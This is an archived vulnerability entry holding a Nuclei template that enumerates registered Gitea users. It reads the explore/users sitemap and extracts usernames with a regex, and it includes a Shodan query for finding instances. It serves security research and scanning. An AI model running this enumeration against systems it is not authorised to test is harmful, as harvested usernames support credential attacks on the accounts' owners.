---
title: 'gitea-userenum: Gitea - User Enumeration'
cve: ''
severity: 低危
type: ''
vendor: gitea
product: Gitea
published: '2026-05-19'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gitea-userenum.yaml
biupoc_url: https://poc.biu.life/ti/dDtOt6dVBZggULrmJc8Xhuo7wXuWNsLYflFY_I0IdWa-fJbAvudDIUhj8jVjYQI-AdAF_zH908cgyjw
references:
- https://github.com/projectdiscovery/nuclei-templates/pull/16194
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gitea-userenum.yaml
- https://www.miggo.io/vulnerability-database/cve/CVE-2025-69413
- https://github.com/go-gitea/gitea/issues/35984
- https://hossted.com/knowledge-base/newsflash/devops/developer-tools/gitea-user-enumeration-via-authentication-response-discrepancy/
- https://cvereports.hashnode.dev/cve-2025-69413-giteas-tattletale-api-user-enumeration-via-error-messages
- https://github.com/p0dalirius/gitea-extract-users
---

# gitea-userenum: Gitea - User Enumeration

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dDtOt6dVBZggULrmJc8Xhuo7wXuWNsLYflFY_I0IdWa-fJbAvudDIUhj8jVjYQI-AdAF_zH908cgyjw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Gitea
- **收录日期**：2026-05-19
- **PoC 状态**：Public

## 描述

Enumerates the users registered in the Gitea web application, a self-hosted all-in-one software development service, including Git hosting, code review, team collaboration, package registry and CI/CD.

## PoC

```yaml
id: gitea-userenum

info:
  name: Gitea - User Enumeration
  author: icarot
  severity: low
  description: |
    Enumerates the users registered in the Gitea web application, a self-hosted all-in-one software development service, including Git hosting, code review, team collaboration, package registry and CI/CD.
  classification:
    cpe: cpe:2.3:a:gitea:gitea:*:*:*:*:*:-:*:*
  metadata:
    max-request: 1
    vendor: gitea
    product: gitea
    shodan-query: title:"Gitea"
  tags: tech,gitea,enumeration

http:
  - method: GET
    path:
      - "{{BaseURL}}/explore/users/sitemap-1.xml"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '/schemas/sitemap/'
          - 'lastmod'
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        name: user
        group: 1
        part: body
        regex:
          - "<loc>https?:\\/\\/.+\\/(?<user>.+)<\\/loc>"
# digest: 4a0a00473045022100c6cc550037e44693c1e1810b1db697259cb017ba7fad185574584bb8ca7f6ee60220176c296dac36bd4e460b9e450bf68de82a45ff6992141c04f80f64b49de47559:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_gitea-userenum-gitea-user-enumeration.yaml`](../../pocs/2026/2026_gitea-userenum-gitea-user-enumeration.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/pull/16194
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/gitea-userenum.yaml
- https://www.miggo.io/vulnerability-database/cve/CVE-2025-69413
- https://github.com/go-gitea/gitea/issues/35984
- https://hossted.com/knowledge-base/newsflash/devops/developer-tools/gitea-user-enumeration-via-authentication-response-discrepancy/
- https://cvereports.hashnode.dev/cve-2025-69413-giteas-tattletale-api-user-enumeration-via-error-messages
- https://github.com/p0dalirius/gitea-extract-users
